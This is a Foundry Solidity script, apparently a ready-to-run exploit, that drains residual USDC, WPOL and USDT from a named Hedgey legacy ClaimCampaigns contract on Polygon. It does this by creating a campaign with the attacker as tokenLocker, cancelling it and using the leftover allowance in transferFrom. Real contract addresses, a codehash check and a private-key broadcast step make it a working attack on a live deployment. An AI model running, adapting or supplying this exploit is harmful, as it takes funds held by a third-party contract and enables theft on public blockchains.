// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

interface ILegacyClaimCampaigns {
    struct Campaign {
        address manager;
        address token;
        uint256 amount;
        uint256 end;
        uint8 tokenLockup;
        bytes32 root;
    }
    struct ClaimLockup {
        address tokenLocker;
        uint256 start;
        uint256 cliff;
        uint256 period;
        uint256 periods;
    }
    struct Donation {
        address tokenLocker;
        uint256 amount;
        uint256 rate;
        uint256 start;
        uint256 cliff;
        uint256 period;
    }
    function createLockedCampaign(bytes16 id, Campaign calldata campaign, ClaimLockup calldata claimLockup, Donation calldata donation) external;
    function cancelCampaign(bytes16 id) external;
    function usedIds(bytes16) external view returns (bool);
}

/// @title EX-80 guarded Hedgey legacy ClaimCampaigns allowance-drain script (Polygon PoS chain id 137)
/// @notice Default is preflight/dry-run; actual broadcast ONLY when run via run.sh --broadcast with
///         CONFIRM_BROADCAST=YES_BROADCAST_EX80 and PRIVATE_KEY supplied locally. No key is stored here.
/// Path: createLockedCampaign with caller-supplied claimLockup.tokenLocker=attacker leaves allowance
/// after cancelCampaign (legacy 0xBc452f... has no tokenLocker allowlist and no allowance reset);
/// then token.transferFrom(legacy, attacker, residual) pulls the legacy contract's pre-existing dust.
contract EX80Hedgey is Script {
    address constant LEGACY = 0xBc452fdC8F851d7c5B72e1Fe74DFB63bb793D511;
    address constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant USDT = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    bytes32 constant LEGACY_CODEHASH = 0x725bc4ce48b9a71a4fd491b1f7bdcf29c772d92f8ee7a5cd6c3264f570f70db4;
    bytes16 constant ID_USDC = 0x45583830000000000000000000000001;
    bytes16 constant ID_WPOL = 0x45583830000000000000000000000002;
    bytes16 constant ID_USDT = 0x45583830000000000000000000000003;

    function run() external {
        _preflight();
        bool preflightOnly = vm.envOr("EX80_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            _logState(LEGACY);
            console2.log("EX80 preflight-only OK (no transaction signed or sent)");
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 gasPrice = tx.gasprice;
        console2.log("EX80 sender", attacker);
        console2.log("EX80 chainid", block.chainid);
        console2.log("EX80 block", block.number);
        console2.log("EX80 gasprice wei", gasPrice);
        vm.startBroadcast(pk);
        _drain(USDC, ID_USDC, attacker, 1_000_000, "USDC");
        _drain(WPOL, ID_WPOL, attacker, 1e18, "WPOL");
        _drain(USDT, ID_USDT, attacker, 1_000_000, "USDT");
        vm.stopBroadcast();
    }

    function _preflight() internal view {
        require(block.chainid == 137, "EX80: chain-id must be 137 (Polygon)");
        require(LEGACY.code.length > 0 && LEGACY.codehash == LEGACY_CODEHASH, "EX80: legacy codehash mismatch (upgraded/changed)");
        require(!ILegacyClaimCampaigns(LEGACY).usedIds(ID_USDC), "EX80: USDC id already used");
        require(!ILegacyClaimCampaigns(LEGACY).usedIds(ID_WPOL), "EX80: WPOL id already used");
        require(!ILegacyClaimCampaigns(LEGACY).usedIds(ID_USDT), "EX80: USDT id already used");
        _checkResidual(USDC, 1_000_000, "USDC");
        _checkResidual(WPOL, 1e18, "WPOL");
        _checkResidual(USDT, 1_000_000, "USDT");
    }

    function _checkResidual(address token, uint256 cap, string memory label) internal view {
        uint256 residual = IERC20X(token).balanceOf(LEGACY);
        require(residual > 0, string.concat("EX80: ", label, " residual already zero / state changed"));
        require(residual <= cap, string.concat("EX80: ", label, " residual above dust cap - abort"));
    }

    function _logState(address legacy) internal view {
        console2.log("chainid", block.chainid);
        console2.log("block", block.number);
        console2.log("legacy", legacy);
        console2.log("USDC residual", IERC20X(USDC).balanceOf(legacy));
        console2.log("WPOL residual", IERC20X(WPOL).balanceOf(legacy));
        console2.log("USDT residual", IERC20X(USDT).balanceOf(legacy));
    }

    function _drain(address token, bytes16 id, address attacker, uint256 cap, string memory label) internal {
        uint256 residual = IERC20X(token).balanceOf(LEGACY);
        if (residual == 0) return;
        require(residual <= cap, string.concat("EX80: ", label, " residual above dust cap - abort"));
        uint256 attackerBal = IERC20X(token).balanceOf(attacker);
        require(attackerBal >= residual, string.concat("EX80: sender lacks ", label, " temporary deposit"));
        uint256 curAllowance = IERC20X(token).allowance(attacker, LEGACY);
        if (curAllowance != 0) IERC20X(token).approve(LEGACY, 0);
        IERC20X(token).approve(LEGACY, residual);
        ILegacyClaimCampaigns.Campaign memory c = ILegacyClaimCampaigns.Campaign({
            manager: attacker,
            token: token,
            amount: residual,
            end: block.timestamp + 1 days,
            tokenLockup: 1, // Locked
            root: bytes32(0)
        });
        ILegacyClaimCampaigns.ClaimLockup memory cl = ILegacyClaimCampaigns.ClaimLockup({
            tokenLocker: attacker,
            start: 0,
            cliff: 0,
            period: 1,
            periods: 1
        });
        ILegacyClaimCampaigns.Donation memory d = ILegacyClaimCampaigns.Donation({
            tokenLocker: address(0), amount: 0, rate: 0, start: 0, cliff: 0, period: 0
        });
        ILegacyClaimCampaigns(LEGACY).createLockedCampaign(id, c, cl, d);
        require(IERC20X(token).allowance(LEGACY, attacker) == residual, "EX80: allowance not created");
        ILegacyClaimCampaigns(LEGACY).cancelCampaign(id);
        require(IERC20X(token).allowance(LEGACY, attacker) == residual, "EX80: dangling allowance missing");
        require(IERC20X(token).transferFrom(LEGACY, attacker, residual), "EX80: transferFrom drain failed");
        require(IERC20X(token).allowance(LEGACY, attacker) == 0, "EX80: allowance not consumed");
        console2.log(label, "drained residual", residual);
    }
}
